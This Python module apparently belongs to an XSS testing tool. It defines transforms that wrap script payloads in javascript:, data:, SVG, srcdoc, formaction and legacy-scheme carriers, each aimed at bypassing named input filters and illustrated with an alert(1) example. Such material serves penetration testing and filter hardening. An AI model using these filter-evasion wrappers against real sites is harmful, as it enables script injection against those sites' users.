"""Protocol-carrier transforms beyond the protocol knowledge catalog."""

from __future__ import annotations

import html
import re

from ._helpers import js_inner
from .base import Transform

_SCHEME = re.compile(r"^[A-Za-z][A-Za-z0-9+.-]*:")


def _strip_js_scheme(value: str) -> str:
    return re.sub(r"(?i)^javascript\s*:\s*", "", value.lstrip())


class ProtoJavascriptPrefixTransform(Transform):
    id = "proto_javascript_prefix"
    name = "javascript: 协议前缀"
    category = "protocol"
    description = "把代码片段放入 javascript: URL 协议载体。"
    applicable_when = ("filter_href_src", "filter_javascript_scheme", "filter_script_keyword")
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc", "markdown")
    risk_note = "CSP script-src、sandbox 与浏览器对 javascript: 的上下文限制都会影响执行。"
    example = "javascript:alert(1)"

    def apply(self, payload: str) -> str:
        if _SCHEME.match(payload.lstrip()) and ":" in payload[:20]:
            return payload
        return f"javascript:{payload}"


class ProtoDataHtmlPrefixTransform(Transform):
    id = "proto_data_html_prefix"
    name = "data:text/html 协议载体"
    category = "protocol"
    description = "把 HTML 片段放入 data:text/html 载体。"
    applicable_when = ("filter_data_scheme", "filter_javascript_scheme", "tag_blacklist")
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "markdown")
    browser_scope = ("chrome", "firefox", "safari", "edge")
    risk_note = "顶层 data: 导航受限；iframe/嵌入还受 sandbox、CSP 与源继承影响。"
    example = "data:text/html,<script>alert(1)</script>"

    def apply(self, payload: str) -> str:
        if payload.lower().startswith("data:text/html"):
            return payload
        return f"data:text/html,{payload}"


class ProtoDataSvgPrefixTransform(Transform):
    id = "proto_data_svg_prefix"
    name = "data:image/svg+xml 协议载体"
    category = "protocol"
    description = "把 SVG/片段放入 data:image/svg+xml 载体。"
    applicable_when = ("filter_data_scheme", "tag_blacklist", "filter_javascript_scheme")
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "markdown")
    browser_scope = ("chrome", "firefox", "safari", "edge")
    risk_note = "需要目标允许 SVG data URI；脚本能力受图片上下文、CSP 与 sandbox 限制。"
    example = "data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>"

    def apply(self, payload: str) -> str:
        if payload.lower().startswith("data:image/svg+xml"):
            return payload
        document = payload
        if "<svg" not in payload.lower():
            document = f"<svg xmlns='http://www.w3.org/2000/svg'>{payload}</svg>"
        return f"data:image/svg+xml,{document}"


class ProtoSchemeRelativeJsTransform(Transform):
    id = "proto_scheme_relative_js"
    name = "协议相对 + javascript:"
    category = "protocol"
    description = "构造 //HOST@javascript: 形式，观察 URL 解析器与过滤器对协议相对 URL 的差异。"
    applicable_when = ("filter_javascript_scheme", "filter_href_src", "filter_waf_regex")
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "markdown")
    risk_note = "现代 URL 解析器通常把 javascript: 视为 userinfo 之前的协议并阻止/视为无效；仅解析差异知识提示。"
    example = "//{HOST}@javascript:alert(1)"

    def apply(self, payload: str) -> str:
        code = _strip_js_scheme(payload)
        return f"//{{HOST}}@javascript:{code}"


class _LegacySchemeTransform(Transform):
    scheme: str = ""
    browser_scope = ("ie",)
    legacy_only = True
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted")

    def apply(self, payload: str) -> str:
        code = _strip_js_scheme(payload)
        return f"{self.scheme}:{code}"


class ProtoVbscriptLegacyTransform(_LegacySchemeTransform):
    id = "proto_vbscript_legacy"
    name = "vbscript:（旧 IE）"
    category = "protocol"
    scheme = "vbscript"
    description = "历史 vbscript: 协议载体，仅作旧 IE 知识提示。"
    applicable_when = ("filter_javascript_scheme", "filter_href_src")
    risk_note = "仅旧 IE/Trident 历史向量；现代浏览器不支持，不生成完整利用链。"
    example = "vbscript:{JSCode}"


class ProtoLivescriptLegacyTransform(_LegacySchemeTransform):
    id = "proto_livescript_legacy"
    name = "livescript:（历史）"
    category = "protocol"
    scheme = "livescript"
    description = "历史 livescript: 协议载体，仅作知识提示。"
    applicable_when = ("filter_javascript_scheme", "filter_href_src")
    risk_note = "历史 Netscape/旧 IE 资料中的协议别名；现代浏览器无此行为。"
    example = "livescript:{JSCode}"


class ProtoMochaLegacyTransform(_LegacySchemeTransform):
    id = "proto_mocha_legacy"
    name = "mocha:（历史）"
    category = "protocol"
    scheme = "mocha"
    description = "历史 mocha: 协议载体，仅作知识提示。"
    applicable_when = ("filter_javascript_scheme", "filter_href_src")
    risk_note = "历史协议别名；现代浏览器无此行为，仅作历史资料对照。"
    example = "mocha:{JSCode}"


class ProtoSrcdocWrapTransform(Transform):
    id = "proto_srcdoc_wrap"
    name = "srcdoc 嵌套载体"
    category = "protocol"
    description = "把 HTML 片段整体转义后放入 iframe srcdoc，形成嵌套文档。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers", "dom_sink_whitelist")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "继承父 CSP；无 sandbox=allow-scripts 时不执行；属性层与嵌套层各有一套解析。"
    example = '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>'

    def apply(self, payload: str) -> str:
        if payload.lstrip().lower().startswith("<iframe"):
            return payload
        return f'<iframe srcdoc="{html.escape(payload, quote=True)}"></iframe>'


class ProtoFormactionWrapTransform(Transform):
    id = "proto_formaction_wrap"
    name = "formaction 协议载体"
    category = "protocol"
    description = "用 formaction=javascript: 搭配 button 作为协议载体（需要交互/提交）。"
    applicable_when = ("filter_href_src", "filter_javascript_scheme", "filter_event_handlers")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "需要激活/提交；现代浏览器对 formaction javascript: 有限制，CSP 也可阻断。"
    example = '<form><button formaction="javascript:alert(1)">x</button></form>'

    def apply(self, payload: str) -> str:
        code = html.escape(_strip_js_scheme(js_inner(payload)), quote=True)
        return f'<form><button formaction="javascript:{code}">x</button></form>'


class ProtoXlinkHrefWrapTransform(Transform):
    id = "proto_xlink_href_wrap"
    name = "xlink:href（SVG）"
    category = "protocol"
    description = "用 SVG a 的 xlink:href 承载 javascript:。"
    applicable_when = ("filter_href_src", "filter_javascript_scheme", "filter_script_keyword")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "dom_sink", "iframe_srcdoc", "xml")
    risk_note = "SVG 命名空间与 xlink 支持影响解析；现代 SVG2 更偏向 href，CSP 仍可阻断。"
    example = '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>'

    def apply(self, payload: str) -> str:
        code = html.escape(_strip_js_scheme(js_inner(payload)), quote=True)
        return f'<svg><a xlink:href="javascript:{code}"><text>x</text></a></svg>'


class ProtoActionWrapTransform(Transform):
    id = "proto_action_wrap"
    name = "form action 协议载体"
    category = "protocol"
    description = "用 form action=javascript: 作为协议载体，需要提交。"
    applicable_when = ("filter_javascript_scheme", "filter_href_src")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "需要提交表单；现代浏览器/ CSP 可能限制 form action 的 javascript:。"
    example = '<form action="javascript:alert(1)"><input type=submit></form>'

    def apply(self, payload: str) -> str:
        code = html.escape(_strip_js_scheme(js_inner(payload)), quote=True)
        return f'<form action="javascript:{code}"><input type=submit></form>'


class ProtoSrcWrapTransform(Transform):
    id = "proto_src_wrap"
    name = "script src 协议载体"
    category = "protocol"
    description = "用 script src=javascript: 作为历史协议载体。"
    applicable_when = ("filter_href_src", "filter_javascript_scheme", "filter_script_keyword")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "现代浏览器通常不会加载 javascript: 作为外部脚本 src；仅历史/解析差异提示。"
    example = '<script src="javascript:alert(1)"></script>'

    def apply(self, payload: str) -> str:
        code = html.escape(_strip_js_scheme(js_inner(payload)), quote=True)
        return f'<script src="javascript:{code}"></script>'


BUILTIN_PROTOCOL_TRANSFORMS: tuple[type[Transform], ...] = (
    ProtoJavascriptPrefixTransform,
    ProtoDataHtmlPrefixTransform,
    ProtoDataSvgPrefixTransform,
    ProtoSchemeRelativeJsTransform,
    ProtoVbscriptLegacyTransform,
    ProtoLivescriptLegacyTransform,
    ProtoMochaLegacyTransform,
    ProtoSrcdocWrapTransform,
    ProtoFormactionWrapTransform,
    ProtoXlinkHrefWrapTransform,
    ProtoActionWrapTransform,
    ProtoSrcWrapTransform,
)
